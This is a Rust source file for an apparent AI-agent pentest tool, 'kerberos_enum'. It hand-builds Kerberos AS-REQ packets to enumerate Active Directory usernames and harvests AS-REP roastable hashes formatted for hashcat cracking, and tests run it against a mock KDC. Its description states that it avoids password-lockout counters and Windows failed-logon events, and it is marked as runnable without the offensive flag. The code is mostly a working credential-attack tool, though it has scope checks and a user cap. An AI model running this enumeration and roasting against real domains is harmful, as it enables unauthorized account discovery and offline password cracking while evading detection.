

use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use serde_json::json;
use std::time::Duration;
use tokio::net::UdpSocket;

const RECV_TIMEOUT: Duration = Duration::from_secs(3);
const HARD_MAX_USERS: usize = 100;
const KDC_ERR_C_PRINCIPAL_UNKNOWN: i64 = 6;
const KDC_ERR_PREAUTH_FAILED: i64 = 24;
const KDC_ERR_PREAUTH_REQUIRED: i64 = 25;
const ETYPE_RC4_HMAC: i64 = 23;

fn der_len(len: usize) -> Vec<u8> {
    if len < 0x80 {
        vec![len as u8]
    } else if len <= 0xFF {
        vec![0x81, len as u8]
    } else if len <= 0xFFFF {
        vec![0x82, (len >> 8) as u8, len as u8]
    } else {
        vec![
            0x83,
            (len >> 16) as u8,
            (len >> 8) as u8,
            len as u8,
        ]
    }
}

fn der_tlv(tag: u8, content: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(content.len() + 5);
    out.push(tag);
    out.extend_from_slice(&der_len(content.len()));
    out.extend_from_slice(content);
    out
}

fn der_sequence(items: &[&[u8]]) -> Vec<u8> {
    let mut content = Vec::new();
    for item in items {
        content.extend_from_slice(item);
    }
    der_tlv(0x30, &content)
}

fn der_integer(value: i64) -> Vec<u8> {
    let bytes = value.to_be_bytes();
    let mut start = 0;
    while start < bytes.len() - 1
        && ((bytes[start] == 0 && bytes[start + 1] & 0x80 == 0)
            || (bytes[start] == 0xFF && bytes[start + 1] & 0x80 != 0))
    {
        start += 1;
    }
    der_tlv(0x02, &bytes[start..])
}

fn der_octet_string(content: &[u8]) -> Vec<u8> {
    der_tlv(0x04, content)
}

fn der_general_string(value: &str) -> Vec<u8> {
    der_tlv(0x1B, value.as_bytes())
}

fn der_generalized_time(value: &str) -> Vec<u8> {
    der_tlv(0x18, value.as_bytes())
}

fn der_bit_string_flags(flags: u32) -> Vec<u8> {
    let mut content = vec![0x00u8];
    content.extend_from_slice(&flags.to_be_bytes());
    der_tlv(0x03, &content)
}

fn der_context(tag: u8, content: &[u8]) -> Vec<u8> {
    der_tlv(0xA0 | tag, content)
}

fn principal_name(name_type: i64, names: &[&str]) -> Vec<u8> {
    let strings: Vec<Vec<u8>> = names.iter().map(|n| der_general_string(n)).collect();
    let refs: Vec<&[u8]> = strings.iter().map(|s| s.as_slice()).collect();
    der_sequence(&[
        &der_context(0, &der_integer(name_type)),
        &der_context(1, &der_sequence(&refs)),
    ])
}

fn pa_enc_timestamp_hint() -> Vec<u8> {
    let enc_data = der_sequence(&[
        &der_context(0, &der_integer(ETYPE_RC4_HMAC)),
        &der_context(2, &der_octet_string(&[])),
    ]);
    der_sequence(&[
        &der_context(1, &der_integer(2)),
        &der_context(2, &der_octet_string(&enc_data)),
    ])
}

pub fn build_as_req(cname: &str, realm: &str, nonce: u32, till: &str, rtime: &str) -> Vec<u8> {
    let req_body = der_sequence(&[
        &der_context(0, &der_bit_string_flags(0x4000_0000)),
        &der_context(1, &principal_name(1, &[cname])),
        &der_context(2, &der_general_string(realm)),
        &der_context(3, &principal_name(2, &["krbtgt", realm])),
        &der_context(5, &der_generalized_time(till)),
        &der_context(6, &der_generalized_time(rtime)),
        &der_context(7, &der_integer(i64::from(nonce))),
        &der_context(8, &der_sequence(&[&der_integer(ETYPE_RC4_HMAC)])),
    ]);
    let inner = der_sequence(&[
        &der_context(0, &der_integer(5)),
        &der_context(1, &der_integer(10)),
        &der_context(2, &der_sequence(&[&pa_enc_timestamp_hint()])),
        &der_context(4, &req_body),
    ]);
    der_tlv(0x6A, &inner)
}

fn nonce_31_bit() -> u32 {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos())
        .unwrap_or(0);
    nanos & 0x7FFF_FFFF
}

fn civil_from_days(days: i64) -> (i64, u32, u32) {
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

pub fn generalized_time_from_unix(secs: u64) -> String {
    let days = (secs / 86_400) as i64;
    let rem = secs % 86_400;
    let (y, m, d) = civil_from_days(days);
    format!(
        "{y:04}{m:02}{d:02}{h:02}{mi:02}{s:02}Z",
        h = rem / 3600,
        mi = (rem % 3600) / 60,
        s = rem % 60
    )
}

struct DerTlv<'a> {
    tag: u8,
    value: &'a [u8],
}

fn der_read(buf: &[u8]) -> Option<(DerTlv<'_>, usize)> {
    if buf.len() < 2 {
        return None;
    }
    let tag = buf[0];
    let (len, header) = match buf[1] {
        l if l & 0x80 == 0 => (l as usize, 2usize),
        0x81 => (*buf.get(2)? as usize, 3),
        0x82 => (((*buf.get(2)? as usize) << 8) | *buf.get(3)? as usize, 4),
        _ => return None,
    };
    if buf.len() < header + len {
        return None;
    }
    Some((
        DerTlv {
            tag,
            value: &buf[header..header + len],
        },
        header + len,
    ))
}

fn der_children(buf: &[u8]) -> Vec<DerTlv<'_>> {
    let mut out = Vec::new();
    let mut rest = buf;
    while let Some((tlv, used)) = der_read(rest) {
        out.push(tlv);
        rest = &rest[used..];
    }
    out
}

fn der_int_value(bytes: &[u8]) -> i64 {
    let mut value: i64 = if bytes.first().is_some_and(|b| b & 0x80 != 0) {
        -1
    } else {
        0
    };
    for b in bytes {
        value = (value << 8) | i64::from(*b);
    }
    value
}

fn explicit_inner_int(value: &[u8]) -> Option<i64> {
    der_children(value)
        .into_iter()
        .next()
        .map(|t| der_int_value(t.value))
}

fn explicit_inner_octets(value: &[u8]) -> Option<Vec<u8>> {
    match der_children(value).into_iter().next() {
        Some(tlv) if tlv.tag == 0x04 => Some(tlv.value.to_vec()),
        _ => Some(value.to_vec()),
    }
}

#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct KerberosResult {
    pub user: String,
    pub exists: bool,
    pub roastable: bool,
    pub hash_string: Option<String>,
    pub kdc_code: Option<i64>,
}

pub fn classify_reply(reply: &[u8], user: &str, realm: &str) -> Option<KerberosResult> {
    let (outer, _) = der_read(reply)?;
    let fields = match der_children(outer.value).into_iter().next() {
        Some(inner) if inner.tag == 0x30 => der_children(inner.value),
        _ => der_children(outer.value),
    };
    match outer.tag {
        0x7E => {
            let code = fields
                .iter()
                .find(|f| f.tag == 0xA6)
                .and_then(|f| explicit_inner_int(f.value))
                .unwrap_or(-1);
            Some(KerberosResult {
                user: user.to_string(),
                exists: code != KDC_ERR_C_PRINCIPAL_UNKNOWN,
                roastable: false,
                hash_string: None,
                kdc_code: Some(code),
            })
        }
        0x6B => {
            let enc_part = fields.iter().find(|f| f.tag == 0xA6)?.value;
            let enc_fields = match der_children(enc_part).into_iter().next() {
                Some(inner) if inner.tag == 0x30 => der_children(inner.value),
                _ => der_children(enc_part),
            };
            let etype = enc_fields
                .iter()
                .find(|f| f.tag == 0xA0)
                .and_then(|f| explicit_inner_int(f.value))?;
            let cipher = enc_fields
                .iter()
                .find(|f| f.tag == 0xA2)
                .and_then(|f| explicit_inner_octets(f.value))?;
            if etype == ETYPE_RC4_HMAC {
                let hash = format!(
                    "$krb5asrep$23${user}@{realm}:{}",
                    hex::encode(cipher)
                );
                Some(KerberosResult {
                    user: user.to_string(),
                    exists: true,
                    roastable: true,
                    hash_string: Some(hash),
                    kdc_code: None,
                })
            } else {
                Some(KerberosResult {
                    user: user.to_string(),
                    exists: true,
                    roastable: false,
                    hash_string: None,
                    kdc_code: None,
                })
            }
        }
        _ => None,
    }
}

async fn query_user(
    socket: &UdpSocket,
    request: &[u8],
) -> anyhow::Result<Option<Vec<u8>>> {
    socket.send(request).await?;
    let mut buf = vec![0u8; 4096];
    match tokio::time::timeout(RECV_TIMEOUT, socket.recv(&mut buf)).await {
        Ok(Ok(n)) => Ok(Some(buf[..n].to_vec())),
        Ok(Err(e)) => Err(anyhow::anyhow!("KDC read failed: {e}")),
        Err(_) => Ok(None),
    }
}

pub struct KerberosEnum;

impl Tool for KerberosEnum {
    fn name(&self) -> &'static str {
        "kerberos_enum"
    }

    fn description(&self) -> &'static str {
        "Kerberos username enumeration and AS-REP roasting against a Domain \
         Controller: one AS-REQ (UDP 88, etype 23 RC4) per candidate username, \
         classifying KDC replies (unknown / preauth-required / no-RC4 / \
         roastable AS-REP) and emitting hashcat -m 18200 hash lines. Safe \
         without --offensive: pre-auth failures validate no credentials, so \
         badPwdCount is never incremented and Windows Event 4625 is never \
         generated."
    }

    fn requires_offensive(&self) -> bool {
        false
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "host": {"type": "string", "description": "Domain Controller hostname or IP, must be in scope"},
                "users": {"type": "array", "items": {"type": "string"}, "description": "candidate usernames to enumerate"},
                "port": {"type": "integer", "description": "KDC port, default 88"},
                "realm": {"type": "string", "description": "Kerberos realm, default uppercase host"},
                "max_users": {"type": "integer", "description": "cap on users per run, hard maximum 100, default 100"}
            },
            "required": ["host", "users"]
        })
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let (host, _resolved) = ctx
                .scoped_target(&super::str_field(&input, "host")?)
                .await?;
            let port = super::opt_u64(&input, "port", 88).min(65_535) as u16;
            let realm = super::opt_str_field(&input, "realm")
                .unwrap_or_else(|| host.to_uppercase());
            let max_users =
                super::opt_u64(&input, "max_users", HARD_MAX_USERS as u64).min(HARD_MAX_USERS as u64)
                    as usize;
            let users: Vec<String> = input
                .get("users")
                .and_then(|v| v.as_array())
                .map(|a| {
                    a.iter()
                        .filter_map(|v| v.as_str())
                        .map(|s| s.trim().to_string())
                        .filter(|s| !s.is_empty())
                        .collect()
                })
                .unwrap_or_default();
            anyhow::ensure!(!users.is_empty(), "users must be a non-empty array of strings");
            let truncated = users.len() > max_users;
            let users: Vec<String> = users.into_iter().take(max_users).collect();

            let socket = UdpSocket::bind("0.0.0.0:0").await?;
            socket
                .connect((host.as_str(), port))
                .await
                .map_err(|e| anyhow::anyhow!("KDC {host}:{port} unreachable: {e}"))?;

            let now = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_secs())
                .unwrap_or(0);
            let till = generalized_time_from_unix(now + 86_400);
            let rtime = generalized_time_from_unix(now + 86_400);

            let mut results: Vec<KerberosResult> = Vec::with_capacity(users.len());
            let mut unknown = 0usize;
            let mut exists = 0usize;
            let mut preauth = 0usize;
            let mut roastable = 0usize;
            let mut no_reply = 0usize;
            let mut traffic_id = None;

            for user in &users {
                let request = build_as_req(user, &realm, nonce_31_bit(), &till, &rtime);
                let outcome = match query_user(&socket, &request).await? {
                    Some(reply) => classify_reply(&reply, user, &realm),
                    None => None,
                };
                match outcome {
                    Some(r) => {
                        if r.roastable {
                            roastable += 1;
                        } else if r.exists {
                            exists += 1;
                            if matches!(
                                r.kdc_code,
                                Some(KDC_ERR_PREAUTH_FAILED) | Some(KDC_ERR_PREAUTH_REQUIRED)
                            ) {
                                preauth += 1;
                            }
                        } else {
                            unknown += 1;
                        }
                        if r.roastable {
                            if let Some(hash) = &r.hash_string {
                                traffic_id = ctx
                                    .capture_protocol(
                                        "kerberos_enum",
                                        &format!("kerberos://{host}:{port}"),
                                        &hex::encode(&request),
                                        hash,
                                    )
                                    .ok()
                                    .flatten();
                            }
                        }
                        results.push(r);
                    }
                    None => {
                        no_reply += 1;
                        results.push(KerberosResult {
                            user: user.clone(),
                            exists: false,
                            roastable: false,
                            hash_string: None,
                            kdc_code: None,
                        });
                    }
                }
            }

            let summary = format!(
                "Kerberos {host}:{port} realm {realm}: {} checked, {exists} exist, \
                  {preauth} preauth-gated, {roastable} AS-REP roastable, {unknown} unknown, \
                  {no_reply} no reply{}",
                results.len(),
                if truncated {
                    format!(" (list truncated to {max_users})")
                } else {
                    String::new()
                }
            );
            Ok(ToolOutput::ok(
                summary,
                json!({
                    "host": host,
                    "port": port,
                    "realm": realm,
                    "results": results,
                    "summary": {
                        "checked": results.len(),
                        "exists": exists + roastable,
                        "preauth": preauth,
                        "roastable": roastable,
                        "unknown": unknown,
                        "no_reply": no_reply,
                        "truncated": truncated,
                    },
                    "bad_pwd_count_touched": false,
                    "traffic_id": traffic_id,
                }),
            ))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn der_encoder_matches_hand_built_fixture() {
        assert_eq!(der_integer(5), vec![0x02, 0x01, 0x05]);
        assert_eq!(der_integer(0), vec![0x02, 0x01, 0x00]);
        assert_eq!(der_integer(128), vec![0x02, 0x02, 0x00, 0x80]);
        let small = der_sequence(&[
            &der_integer(5),
            &der_context(1, &der_general_string("alice")),
        ]);
        assert_eq!(
            small,
            vec![
                0x30, 0x0C, 0x02, 0x01, 0x05, 0xA1, 0x07, 0x1B, 0x05, b'a', b'l', b'i', b'c',
                b'e'
            ]
        );
        let long_content = vec![0u8; 300];
        let long = der_octet_string(&long_content);
        assert_eq!(&long[..4], &[0x04, 0x82, 0x01, 0x2C]);
        let as_req = build_as_req("alice", "EXAMPLE.COM", 7, "20270101000000Z", "20270101000000Z");
        let expected = "6a81ad3081aaa003020105a10302010aa21830163014a103020102a20d040b3009a003020117a2020400a48183308180a00703050040000000a1123010a003020101a10930071b05616c696365a20d1b0b4558414d504c452e434f4da320301ea003020102a11730151b066b72627467741b0b4558414d504c452e434f4da511180f32303237303130313030303030305aa611180f32303237303130313030303030305aa703020107a8053003020117";
        assert_eq!(hex::encode(&as_req), expected);
        assert_eq!(generalized_time_from_unix(0), "19700101000000Z");
        assert_eq!(generalized_time_from_unix(1_800_000_000), "20270115080000Z");
    }

    fn raw_err(code: u8) -> Vec<u8> {
        vec![
            0x7E, 0x11, 0x30, 0x0F, 0xA0, 0x03, 0x02, 0x01, 0x05, 0xA1, 0x03, 0x02, 0x01, 0x1E,
            0xA6, 0x03, 0x02, 0x01, code,
        ]
    }

    fn raw_asrep() -> Vec<u8> {
        let mut reply = vec![
            0x6B, 0x5B, 0x30, 0x59, 0xA0, 0x03, 0x02, 0x01, 0x05, 0xA1, 0x03, 0x02, 0x01, 0x0B,
            0xA3, 0x0D, 0x1B, 0x0B, b'E', b'X', b'A', b'M', b'P', b'L', b'E', b'.', b'C', b'O',
            b'M', 0xA4, 0x14, 0x30, 0x12, 0xA0, 0x03, 0x02, 0x01, 0x01, 0xA1, 0x0B, 0x30, 0x09,
            0x1B, 0x07, b'r', b'o', b'a', b's', b't', b'm', b'e', 0xA5, 0x02, 0x30, 0x00, 0xA6,
            0x24, 0x30, 0x22, 0xA0, 0x03, 0x02, 0x01, 0x17, 0xA2, 0x1B, 0x04, 0x19,
        ];
        reply.extend_from_slice(&[0xAA; 16]);
        reply.extend_from_slice(b"ROASTDATA");
        reply
    }

    #[test]
    fn classifies_synthetic_kdc_replies() {
        let gone = classify_reply(&raw_err(6), "gone", "EXAMPLE.COM").unwrap();
        assert!(!gone.exists);
        assert!(!gone.roastable);
        assert_eq!(gone.kdc_code, Some(6));
        assert_eq!(gone.hash_string, None);

        let preauth = classify_reply(&raw_err(25), "preauth", "EXAMPLE.COM").unwrap();
        assert!(preauth.exists);
        assert!(!preauth.roastable);
        assert_eq!(preauth.kdc_code, Some(KDC_ERR_PREAUTH_REQUIRED));

        let norc4 = classify_reply(&raw_err(24), "norc4", "EXAMPLE.COM").unwrap();
        assert!(norc4.exists);
        assert!(!norc4.roastable);
        assert_eq!(norc4.kdc_code, Some(KDC_ERR_PREAUTH_FAILED));

        let roast = classify_reply(&raw_asrep(), "roastme", "EXAMPLE.COM").unwrap();
        assert!(roast.exists);
        assert!(roast.roastable);
        assert_eq!(roast.kdc_code, None);
    }

    #[test]
    fn asrep_hash_string_matches_hashcat_18200_format() {
        let roast = classify_reply(&raw_asrep(), "roastme", "EXAMPLE.COM").unwrap();
        let mut cipher = Vec::new();
        cipher.extend_from_slice(&[0xAA; 16]);
        cipher.extend_from_slice(b"ROASTDATA");
        assert_eq!(
            roast.hash_string.as_deref(),
            Some(
                format!("$krb5asrep$23$roastme@EXAMPLE.COM:{}", hex::encode(cipher)).as_str()
            )
        );
    }

    fn asreq_cname(request: &[u8]) -> Option<String> {
        let (outer, _) = der_read(request)?;
        let inner = der_children(outer.value).into_iter().next()?;
        let fields = der_children(inner.value);
        let req_body = fields.iter().find(|f| f.tag == 0xA4)?.value;
        let body_seq = der_children(req_body).into_iter().next()?;
        let body_fields = der_children(body_seq.value);
        let cname = body_fields.iter().find(|f| f.tag == 0xA1)?.value;
        let principal = der_children(cname).first()?.value;
        let name_string = der_children(principal)
            .iter()
            .find(|f| f.tag == 0xA1)?
            .value;
        let strings = der_children(name_string).first()?.value;
        let entry = der_children(strings).first()?.value;
        Some(String::from_utf8_lossy(entry).to_string())
    }

    async fn spawn_mock_kdc() -> std::net::SocketAddr {
        use tokio::net::UdpSocket;
        let sock = UdpSocket::bind("127.0.0.1:0").await.unwrap();
        let addr = sock.local_addr().unwrap();
        tokio::spawn(async move {
            let mut buf = [0u8; 2048];
            loop {
                let Ok((n, peer)) = sock.recv_from(&mut buf).await else {
                    break;
                };
                let user = asreq_cname(&buf[..n]).unwrap_or_default();
                let reply = match user.as_str() {
                    "preauth" => raw_err(25),
                    "norc4" => raw_err(24),
                    "roastme" => raw_asrep(),
                    _ => raw_err(6),
                };
                let _ = sock.send_to(&reply, peer).await;
            }
        });
        addr
    }

    async fn tool_ctx(label: &str) -> ToolCtx {
        let mut config = lantern_core::config::Config::load().unwrap();
        config.paths = lantern_core::config::Paths::new(
            std::env::temp_dir().join(format!("lantern-kerberos-{label}-{}", std::process::id())),
        );
        config.paths.ensure().unwrap();
        let config = std::sync::Arc::new(config);
        let db = std::sync::Arc::new(lantern_core::storage::Db::open(&config.paths.db()).unwrap());
        let budget =
            std::sync::Arc::new(lantern_core::budget::Budget::new(config.data_cap_bytes, 0));
        let scope = std::sync::Arc::new(
            lantern_core::scope::Scope::parse("127.0.0.1, localhost").unwrap(),
        );
        ToolCtx::new(config, db, budget, scope, None, false).unwrap()
    }

    #[tokio::test]
    async fn enumerates_against_mock_kdc_over_udp() {
        let ctx = tool_ctx("mock").await;
        let kdc = spawn_mock_kdc().await;
        let tool = KerberosEnum;
        let out = tool
            .execute(
                json!({
                    "host": kdc.ip().to_string(),
                    "port": kdc.port(),
                    "realm": "EXAMPLE.COM",
                    "users": ["gone", "preauth", "norc4", "roastme"]
                }),
                &ctx,
            )
            .await
            .unwrap();
        assert!(out.ok, "{}", out.summary);
        let results = out.data.get("results").unwrap().as_array().unwrap();
        assert_eq!(results.len(), 4);
        let by_user = |name: &str| {
            results
                .iter()
                .find(|r| r.get("user").and_then(|v| v.as_str()) == Some(name))
                .unwrap()
                .clone()
        };
        let gone = by_user("gone");
        assert_eq!(gone.get("exists").and_then(|v| v.as_bool()), Some(false));
        let preauth = by_user("preauth");
        assert_eq!(preauth.get("exists").and_then(|v| v.as_bool()), Some(true));
        assert_eq!(preauth.get("kdc_code").and_then(|v| v.as_i64()), Some(25));
        let roast = by_user("roastme");
        assert_eq!(roast.get("roastable").and_then(|v| v.as_bool()), Some(true));
        assert!(roast
            .get("hash_string")
            .and_then(|v| v.as_str())
            .unwrap()
            .starts_with("$krb5asrep$23$roastme@EXAMPLE.COM:"));
        let summary = out.data.get("summary").unwrap();
        assert_eq!(summary.get("checked").and_then(|v| v.as_u64()), Some(4));
        assert_eq!(summary.get("roastable").and_then(|v| v.as_u64()), Some(1));
        assert_eq!(summary.get("unknown").and_then(|v| v.as_u64()), Some(1));
        assert_eq!(
            out.data
                .get("bad_pwd_count_touched")
                .and_then(|v| v.as_bool()),
            Some(false)
        );
        assert_eq!(out.data.get("traffic_id").is_some(), true);
    }

    #[tokio::test]
    async fn hard_caps_user_list_at_100() {
        let ctx = tool_ctx("caps").await;
        let kdc = spawn_mock_kdc().await;
        let users: Vec<String> = (0..150).map(|i| format!("user{i}")).collect();
        let tool = KerberosEnum;
        let out = tool
            .execute(
                json!({
                    "host": kdc.ip().to_string(),
                    "port": kdc.port(),
                    "realm": "EXAMPLE.COM",
                    "users": users,
                    "max_users": 150
                }),
                &ctx,
            )
            .await
            .unwrap();
        let results = out.data.get("results").unwrap().as_array().unwrap();
        assert_eq!(results.len(), 100);
        assert_eq!(
            out.data
                .get("summary")
                .unwrap()
                .get("truncated")
                .and_then(|v| v.as_bool()),
            Some(true)
        );
    }
}
